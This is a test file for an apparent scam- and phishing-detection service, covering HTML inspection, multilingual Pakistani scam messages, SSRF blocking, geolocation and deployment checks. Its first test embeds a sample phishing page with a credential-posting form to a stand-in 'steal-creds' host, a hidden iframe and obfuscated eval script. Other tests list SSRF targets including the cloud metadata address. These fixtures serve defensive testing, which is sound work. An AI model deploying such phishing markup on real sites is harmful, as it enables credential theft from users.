const fs = require('fs');
const path = require('path');
const request = require('supertest');
const mongoose = require('mongoose');
const bcrypt = require('bcryptjs');
const axios = require('axios');
const { MongoMemoryServer } = require('mongodb-memory-server');
const createApp = require('../src/app');
const { User, UserSettings } = require('../src/models');
const { inspectHtmlPassive } = require('../src/services/websiteIntelService');
const { lookupWebsiteGeoLocation, detectCdnOrProxy, clearGeoCache } = require('../src/services/geoLocationService');

let mongod;
let app;

beforeAll(async () => {
  process.env.NODE_ENV = 'test';
  mongod = await MongoMemoryServer.create();
  await mongoose.connect(mongod.getUri());
  app = createApp();
});

afterAll(async () => {
  await mongoose.disconnect();
  if (mongod) await mongod.stop();
});

beforeEach(async () => {
  clearGeoCache();
  const collections = await mongoose.connection.db.collections();
  for (const col of collections) {
    await col.deleteMany({});
  }
});

async function createAndLoginUser(email, role = 'user') {
  const user = await User.create({
    firstName: 'Cap',
    lastName: 'Tester',
    authMethod: 'email',
    email,
    passwordHash: await bcrypt.hash('StrongPass@2026!', 8),
    role,
    status: 'active',
    isVerified: true,
    acceptedTermsAt: new Date(),
  });
  await UserSettings.create({ userId: user._id });

  const agent = request.agent(app);
  const loginRes = await agent
    .post('/api/v1/auth/login')
    .send({ identifier: email, password: 'StrongPass@2026!' })
    .expect(200);
  return { agent, user, csrfToken: loginRes.body.data.csrfToken };
}

describe('9 Approved Capabilities, 21 Protected Scanners & IP Geo-Location Intelligence', () => {
  it('detects fake login forms, visual brand clones, and passive obfuscated scripts without false-flagging clean HTML', () => {
    const phishHtml = `
      <html>
        <head><title>PayPal Account Security — Sign In</title></head>
        <body>
          <img src="https://www.paypal.com/favicon.ico" />
          <form action="https://steal-creds.tk/collect" method="POST">
            <input type="password" name="mpin_code" />
          </form>
          <iframe src="https://bad.xyz/track" style="display:none" width="0" height="0"></iframe>
          <script src="http://198.51.100.2/payload.js"></script>
          <script>eval(atob("YWxlcnQoMSk="));</script>
        </body>
      </html>
    `;
    const res = inspectHtmlPassive(phishHtml, 'https://paypa1-support.example/login');
    expect(res.inspected).toBe(true);
    expect(res.hasPasswordInput).toBe(true);
    expect(res.referencedBrandInTitle).toBe('PayPal');
    expect(res.clonedBrandAssets.length).toBeGreaterThan(0);
    expect(res.hiddenIframeCount).toBe(1);
    expect(res.suspiciousScriptPatterns).toBeGreaterThanOrEqual(2);
    expect(res.suspiciousExternalScripts.length).toBe(1);

    const cleanHtml = '<html><head><title>Example Portal</title></head><body><h1>Welcome</h1></body></html>';
    const clean = inspectHtmlPassive(cleanHtml, 'https://example.com');
    expect(clean.hiddenIframeCount).toBe(0);
    expect(clean.suspiciousScriptPatterns).toBe(0);
    expect(clean.clonedBrandAssets.length).toBe(0);
  });

  it('detects Pakistan-specific scam intelligence in English, Urdu script, and Roman Urdu across categories', async () => {
    const { agent, csrfToken } = await createAndLoginUser('pkscam@example.com');

    const cases = [
      { msg: 'Urgent JazzCash biometric verification: share your MPIN code or account band ho jayega', code: 'PAKISTAN_WALLET_IMPERSONATION' },
      { msg: 'NADRA Ehsaas Program 25000 imdad approved! Pay processing charges via link', code: 'PAKISTAN_GOVT_IMPERSONATION' },
      { msg: 'اپکا بینک اکاؤنٹ بند ہو جائے گا فوری تصدیق کریں HBL biometric', code: 'PAKISTAN_SCAM_URDU_PATTERNS' },
      { msg: 'TCS parcel held at customs Pakistan; pay duty fee for address update', code: 'PAKISTAN_COURIER_CUSTOMS_SCAM' },
    ];

    for (const c of cases) {
      const res = await agent
        .post('/api/v1/scans/message')
        .set('X-CSRF-Token', csrfToken)
        .send({ messageText: c.msg, channel: 'whatsapp' })
        .expect(200);
      expect(res.body.data.result.riskFactors.some((f) => f.code === c.code)).toBe(true);
    }
  });

  it('enforces explicit consent on Automatic Website Monitoring, supports pause/rescan/delete, and supports Historical Intelligence', async () => {
    const { agent, csrfToken } = await createAndLoginUser('monitor@example.com');

    // Reject missing consent
    const noConsent = await agent
      .post('/api/v1/monitoring')
      .set('X-CSRF-Token', csrfToken)
      .send({ url: 'https://paypa1-alert-test.tk', consentGranted: false });
    expect(noConsent.status).toBe(400);

    // Create monitor with explicit consent (high-risk phishing domain triggers notification)
    const createRes = await agent
      .post('/api/v1/monitoring')
      .set('X-CSRF-Token', csrfToken)
      .send({
        url: 'https://paypa1-alert-test.tk',
        label: 'Suspicious Lookalike',
        intervalMinutes: 60,
        consentGranted: true,
        emailAlerts: false,
        inAppAlerts: true,
      })
      .expect(201);
    const siteId = createRes.body.data.site._id;
    expect(createRes.body.data.site.consentGranted).toBe(true);
    expect(createRes.body.data.site.history.length).toBeGreaterThanOrEqual(1);

    await agent.patch(`/api/v1/monitoring/${siteId}`).set('X-CSRF-Token', csrfToken).send({ isActive: false }).expect(200);
    await agent.post(`/api/v1/monitoring/${siteId}/check`).set('X-CSRF-Token', csrfToken).expect(200);
    const listRes = await agent.get('/api/v1/monitoring').expect(200);
    expect(listRes.body.data.sites.length).toBe(1);
    await agent.delete(`/api/v1/monitoring/${siteId}`).set('X-CSRF-Token', csrfToken).expect(200);

    // Historical Intelligence endpoint (graceful external fallback in test mode + SSRF block)
    const histBad = await agent
      .post('/api/v1/scans/history-intel')
      .set('X-CSRF-Token', csrfToken)
      .send({ target: 'http://127.0.0.1:5000' });
    expect(histBad.status).toBe(400);

    const histOk = await agent
      .post('/api/v1/scans/history-intel')
      .set('X-CSRF-Token', csrfToken)
      .send({ target: 'https://example.com' })
      .expect(200);
    expect(histOk.body.data.historyIntel.domain).toBe('example.com');
  });

  it('validates Website IP & Geo-Location Intelligence, SSRF private IP rejection, CDN detection, and non-fraud cross-border notice', async () => {
    const { agent, csrfToken } = await createAndLoginUser('geo@example.com');

    // SSRF rejection for private/loopback/metadata IPs and localhost
    for (const privateTarget of ['127.0.0.1', '10.0.0.1', '192.168.1.10', '169.254.169.254', 'http://localhost:5000', '::1']) {
      const blocked = await agent
        .post('/api/v1/scans/geolocation')
        .set('X-CSRF-Token', csrfToken)
        .send({ target: privateTarget });
      expect(blocked.status).toBe(400);
      expect(blocked.body.success).toBe(false);
    }

    // Mocked public IP geo response & RDAP netblock without leaking any private GPS
    const origAdapter = axios.defaults.adapter;
    axios.defaults.adapter = async function mockGeoHttp(reqCfg) {
      if (String(reqCfg.url).includes('ipwho.is/')) {
        return {
          status: 200,
          statusText: 'OK',
          headers: { 'content-type': 'application/json' },
          data: {
            success: true,
            country: 'United States',
            country_code: 'US',
            region: 'California',
            city: 'San Francisco',
            latitude: 37.7749,
            longitude: -122.4194,
            timezone: { id: 'America/Los_Angeles' },
            connection: { asn: 13335, org: 'Cloudflare, Inc.', isp: 'Cloudflare, Inc.', domain: 'cloudflare.com' },
          },
          config: reqCfg,
        };
      }
      if (String(reqCfg.url).includes('rdap.org/ip/')) {
        return {
          status: 200,
          statusText: 'OK',
          headers: { 'content-type': 'application/json' },
          data: { handle: 'NET-1-1-1-0-1', name: 'APNIC-LABS', country: 'AU', startAddress: '1.1.1.0', endAddress: '1.1.1.255' },
          config: reqCfg,
        };
      }
      return { status: 404, statusText: 'Not Found', headers: {}, data: {}, config: reqCfg };
    };

    try {
      const geoRes = await lookupWebsiteGeoLocation({
        target: '1.1.1.1',
        claimedCountry: 'Pakistan',
        skipExternalInTest: false,
      });
      expect(geoRes.primaryIp).toBe('1.1.1.1');
      expect(geoRes.location.country).toBe('United States');
      expect(geoRes.cdnAssessment.isCdnOrSharedProxy).toBe(true);
      expect(geoRes.claimedComparison.matches).toBe(false);
      expect(geoRes.claimedComparison.fraudPenaltyApplied).toBe(false);
      expect(geoRes.claimedComparison.interpretation).toContain('NOT treated as fraud');

      // HTTP endpoint smoke check
      const apiGeo = await agent
        .post('/api/v1/scans/geolocation')
        .set('X-CSRF-Token', csrfToken)
        .send({ target: '8.8.8.8', claimedCountry: 'United States' })
        .expect(200);
      expect(apiGeo.body.data.geoReport.primaryIp).toBe('8.8.8.8');
      expect(apiGeo.body.data.geoReport.privacyGuarantee).toContain('Never requests user GPS');
    } finally {
      axios.defaults.adapter = origAdapter;
    }

    expect(detectCdnOrProxy({ org: 'Amazon CloudFront', ptrRecords: ['server-1.cloudfront.net'] }).isCdnOrSharedProxy).toBe(true);
  });

  it('verifies Manifest V3 Browser Extension compliance and local heuristic check', () => {
    const extDir = path.resolve(__dirname, '../../extension');
    const manifest = JSON.parse(fs.readFileSync(path.join(extDir, 'manifest.json'), 'utf8'));
    expect(manifest.manifest_version).toBe(3);
    expect(manifest.permissions).toEqual(['activeTab', 'storage']);
    expect(manifest.permissions).not.toContain('<all_urls>');
    expect(fs.existsSync(path.join(extDir, 'icons/icon16.png'))).toBe(true);
    expect(fs.existsSync(path.join(extDir, 'icons/icon48.png'))).toBe(true);
    expect(fs.existsSync(path.join(extDir, 'icons/icon128.png'))).toBe(true);

    const { analyzeUrlLocally, validateSecureEndpointUrl } = require('../../extension/popup.js');
    const bad = analyzeUrlLocally('http://paypa1-verify.tk/login');
    expect(bad.supported).toBe(true);
    expect(bad.score).toBeGreaterThanOrEqual(50);

    const safe = analyzeUrlLocally('https://example.com');
    expect(safe.supported).toBe(true);
    expect(safe.level).toBe('low');

    const internal = analyzeUrlLocally('chrome://extensions');
    expect(internal.supported).toBe(false);

    expect(validateSecureEndpointUrl('https://api.example.com/api/v1').valid).toBe(true);
    expect(validateSecureEndpointUrl('http://localhost:5000/api/v1').valid).toBe(true);
    expect(validateSecureEndpointUrl('http://evil.example.com/api/v1').valid).toBe(false);
  });

  it('verifies consolidated core website, link, domain, email, message, payment, and VirusTotal 404 semantics', async () => {
    const { agent, csrfToken } = await createAndLoginUser('all21@example.com');

    const jsonScans = [
      ['/api/v1/scans/link', { url: 'http://bit.ly/test-check', skipLiveFetch: true }],
      ['/api/v1/scans/domain', { domain: 'example.com' }],
      ['/api/v1/scans/payment', { instructionText: 'Send to personal account via friends and family gift card and share OTP' }],
      ['/api/v1/scans/email', { senderEmail: 'alert@paypa1.tk', subject: 'Urgent', body: 'Share your OTP immediately' }],
      ['/api/v1/scans/message', { messageText: 'Do not tell anyone, I am stuck at airport, send money urgently via Easypaisa!' }],
    ];

    for (const [endpoint, body] of jsonScans) {
      const r = await agent.post(endpoint).set('X-CSRF-Token', csrfToken).send(body);
      if (r.status !== 200) {
        throw new Error(`Endpoint ${endpoint} failed with ${r.status}: ${JSON.stringify(r.body)}`);
      }
      expect(r.body.data.scan._id).toBeTruthy();
      expect(Array.isArray(r.body.data.result.detectionMethods)).toBe(true);
      expect(Array.isArray(r.body.data.result.riskFactors)).toBe(true);
      expect(Array.isArray(r.body.data.result.recommendedActions)).toBe(true);
    }

    // VirusTotal HTTP 404 must resolve as knownRecord: false (not_found), never as an error
    const { checkVirusTotalUrl } = require('../src/providers/threatIntelProviders');
    const config = require('../src/config/env');
    const vtAxios = require('axios');
    const origVtAdapter = vtAxios.defaults.adapter;
    const prevVtKey = config.providers.virusTotalApiKey;
    config.providers.virusTotalApiKey = 'test-vt-key';
    vtAxios.defaults.adapter = async (cfg) => ({
      status: 404,
      statusText: 'Not Found',
      headers: { 'content-type': 'application/json' },
      data: { error: { code: 'NotFoundError', message: 'URL not found' } },
      config: cfg,
    });
    try {
      const vtRes = await checkVirusTotalUrl('https://fresh-example-site.example');
      expect(vtRes.status).toBe('not_found');
      expect(vtRes.data.knownRecord).toBe(false);
    } finally {
      vtAxios.defaults.adapter = origVtAdapter;
      config.providers.virusTotalApiKey = prevVtKey;
    }
  });

  it('performs consolidated Brand & Website Visual Clone comparison on /scans/brand with SSRF protection and non-fraud safeguard', async () => {
    const { agent, csrfToken } = await createAndLoginUser('visualclone@example.com');
    const paypalFixturePath = path.resolve(__dirname, '../src/fixtures/visualReferences/paypal.png');
    expect(fs.existsSync(paypalFixturePath)).toBe(true);
    const fixtureBuf = fs.readFileSync(paypalFixturePath);

    // SSRF rejection on /scans/brand
    const ssrfRes = await agent
      .post('/api/v1/scans/brand')
      .set('X-CSRF-Token', csrfToken)
      .send({ url: 'http://127.0.0.1:5000/login', claimedBrand: 'PayPal' });
    expect(ssrfRes.status).toBe(400);

    // Mock Python CV engine response so unit suite works cleanly without live port 8000 daemon
    const origAdapter = axios.defaults.adapter;
    const prevEnableAi = process.env.ENABLE_AI_IN_TESTS;
    process.env.ENABLE_AI_IN_TESTS = 'true';
    axios.defaults.adapter = async function mockVisualCvHttp(reqCfg) {
      if (String(reqCfg.url).includes('/analyze/visual-compare')) {
        return {
          status: 200,
          statusText: 'OK',
          headers: { 'content-type': 'application/json' },
          data: {
            success: true,
            data: {
              phash_similarity: 0.92,
              dhash_similarity: 0.89,
              layout_similarity: 0.94,
              logo_region_similarity: 0.91,
              palette_similarity: 0.95,
              overall_similarity: 0.923,
              methods: ['perceptual_phash', 'gradient_dhash', 'spatial_luminance_layout', 'header_logo_region', 'rgb_bhattacharyya_palette'],
            },
          },
          config: reqCfg,
        };
      }
      if (String(reqCfg.url).includes('/analyze/image')) {
        return {
          status: 200,
          statusText: 'OK',
          headers: { 'content-type': 'application/json' },
          data: {
            success: true,
            data: { width: 320, height: 200, phash: 'abcd1234', dhash: '1234abcd', ela_mean: 2.1, anomaly_score: 0, editor_markers: [] },
          },
          config: reqCfg,
        };
      }
      throw new Error(`Unexpected external URL in isolated test: ${reqCfg.url}`);
    };

    try {
      // 1. High visual similarity on unrelated domain triggers VISUAL_CLONE_SIMILARITY_HIGH + non-fraud caveat
      const spoofedRes = await agent
        .post('/api/v1/scans/brand')
        .set('X-CSRF-Token', csrfToken)
        .field('claimedBrand', 'PayPal')
        .field('targetUrl', 'https://login-example-support.example')
        .attach('evidenceFiles', fixtureBuf, { filename: 'suspect.png', contentType: 'image/png' })
        .expect(200);

      const vc = spoofedRes.body.data.result.rawDetails.visualComparison;
      expect(vc.available).toBe(true);
      expect(vc.domainMismatch).toBe(true);
      expect(vc.metrics.overallSimilarity).toBeGreaterThanOrEqual(0.9);
      expect(vc.nonFraudDisclaimer).toContain('never proof of fraud');
      expect(spoofedRes.body.data.result.riskFactors.some((f) => f.code === 'VISUAL_CLONE_SIMILARITY_HIGH')).toBe(true);

      // 2. Same visual screenshot on official paypal.com domain does NOT penalize as clone
      const officialRes = await agent
        .post('/api/v1/scans/brand')
        .set('X-CSRF-Token', csrfToken)
        .field('claimedBrand', 'PayPal')
        .field('targetUrl', 'https://www.paypal.com/signin')
        .attach('evidenceFiles', fixtureBuf, { filename: 'official.png', contentType: 'image/png' })
        .expect(200);

      const officialVc = officialRes.body.data.result.rawDetails.visualComparison;
      expect(officialVc.domainMatchesOfficial).toBe(true);
      expect(officialVc.domainMismatch).toBe(false);
      expect(officialRes.body.data.result.riskFactors.some((f) => f.code === 'VISUAL_CLONE_SIMILARITY_HIGH')).toBe(false);
    } finally {
      axios.defaults.adapter = origAdapter;
      if (prevEnableAi === undefined) delete process.env.ENABLE_AI_IN_TESTS;
      else process.env.ENABLE_AI_IN_TESTS = prevEnableAi;
    }
  });

  it('validates Vercel Multi-Service configuration, serverless Express handler export, and authenticated monitoring cron endpoint', async () => {
    const rootVercel = JSON.parse(fs.readFileSync(path.resolve(__dirname, '../../vercel.json'), 'utf8'));
    expect(rootVercel.services.frontend.framework).toBe('vite');
    expect(rootVercel.services.backend.framework).toBe('express');
    expect(rootVercel.services.backend.entrypoint).toBe('api/index.js');
    expect(rootVercel.services.backend.bindings[0]).toMatchObject({
      type: 'service',
      service: 'ai_engine',
      format: 'url',
      env: 'AI_SERVICE_URL',
    });
    expect(rootVercel.services.ai_engine.framework).toBe('flask');
    expect(rootVercel.services.ai_engine.entrypoint).toBe('app:app');
    expect(rootVercel.services.frontend.rewrites).toEqual([
      { source: '/(.*)', destination: '/index.html' },
    ]);
    expect(rootVercel.rewrites[0].destination.service).toBe('backend');
    expect(rootVercel.rewrites[1].destination.service).toBe('frontend');
    expect(Array.isArray(rootVercel.headers)).toBe(true);
    const headerKeys = rootVercel.headers[0].headers.map((h) => h.key);
    expect(headerKeys).toContain('Content-Security-Policy');
    expect(headerKeys).toContain('X-Content-Type-Options');
    expect(headerKeys).toContain('X-Frame-Options');
    const spaFallback = rootVercel.rewrites[rootVercel.rewrites.length - 1];
    expect(spaFallback.source).toBe('/(.*)');
    expect(spaFallback.destination).toEqual({ service: 'frontend' });

    // Unauthorized CORS origin returns HTTP 403 CORS_FORBIDDEN (not 500)
    const corsRes = await request(app)
      .post('/api/v1/auth/login')
      .set('Origin', 'https://evil-untrusted-origin.example')
      .send({});
    expect(corsRes.status).toBe(403);
    expect(corsRes.body.error.code).toBe('CORS_FORBIDDEN');

    // AI Engine cold-start timeouts increased & unreachable degrades gracefully
    const aiClientSrc = fs.readFileSync(path.resolve(__dirname, '../src/services/aiEngineClient.js'), 'utf8');
    expect(aiClientSrc).toContain('timeout: 7500');
    expect(aiClientSrc).toContain('timeoutMs = 9500');

    const axios = require('axios');
    const { getAiEngineHealth } = require('../src/services/aiEngineClient');
    const origGet = axios.get;
    try {
      let attempts = 0;
      axios.get = async () => {
        attempts += 1;
        if (attempts === 1) {
          const e = new Error('timeout of 7500ms exceeded');
          e.code = 'ECONNABORTED';
          throw e;
        }
        return { status: 200, data: { status: 'ok' } };
      };
      const recovered = await getAiEngineHealth();
      expect(recovered.available).toBe(true);
      expect(attempts).toBe(2);

      axios.get = async () => {
        const e = new Error('connect ECONNREFUSED');
        e.code = 'ECONNREFUSED';
        throw e;
      };
      const down = await getAiEngineHealth();
      expect(down.available).toBe(false);
    } finally {
      axios.get = origGet;
    }

    // Serverless entrypoint exports callable async handler cleanly without calling app.listen()
    const serverlessHandler = require('../api/index.js');
    expect(typeof serverlessHandler).toBe('function');

    // CJS/ESM interop resolver supports bare function, .default wrapper, .createApp named, and nested .default.default
    const { resolveExport } = require('../src/utils/cjsInterop');
    const createAppMod = require('../src/app');
    expect(typeof createAppMod).toBe('function');
    expect(typeof createAppMod.default).toBe('function');
    expect(typeof createAppMod.createApp).toBe('function');
    const sampleFn = () => 'ok';
    expect(resolveExport(sampleFn, 'createApp')).toBe(sampleFn);
    expect(resolveExport({ default: sampleFn }, 'createApp')).toBe(sampleFn);
    expect(resolveExport({ createApp: sampleFn }, 'createApp')).toBe(sampleFn);
    expect(resolveExport({ default: { default: sampleFn } }, 'createApp')).toBe(sampleFn);

    // Vercel serverless logger must never load pino-pretty worker transport even if NODE_ENV !== 'production'
    const loggerMod = require('../src/config/logger');
    const config = require('../src/config/env');
    const prevIsVercel = config.isVercel;
    const prevIsProd = config.isProd;
    const prevIsTest = config.isTest;
    try {
      config.isVercel = true;
      config.isProd = false;
      config.isTest = false;
      expect(loggerMod.buildDevTransport()).toBeUndefined();
      config.isVercel = false;
      config.isProd = true;
      expect(loggerMod.buildDevTransport()).toBeUndefined();
    } finally {
      config.isVercel = prevIsVercel;
      config.isProd = prevIsProd;
      config.isTest = prevIsTest;
    }

    // Unconfigured CRON_SECRET rejects cleanly (503)
    const prevCronSecret = config.cronSecret;
    try {
      config.cronSecret = '';
      await request(app).get('/api/v1/monitoring/cron/run').expect(503);

      config.cronSecret = 'test_vercel_cron_secret_123456';
      await request(app).post('/api/v1/monitoring/cron/run').expect(401);
      await request(app)
        .post('/api/v1/monitoring/cron/run')
        .set('Authorization', 'Bearer wrong_secret')
        .expect(401);

      const okRes = await request(app)
        .get('/api/v1/monitoring/cron/run')
        .set('Authorization', 'Bearer test_vercel_cron_secret_123456')
        .expect(200);
      expect(okRes.body.success).toBe(true);
      expect(okRes.body.data.checkedAt).toBeTruthy();
    } finally {
      config.cronSecret = prevCronSecret;
    }
  });
});
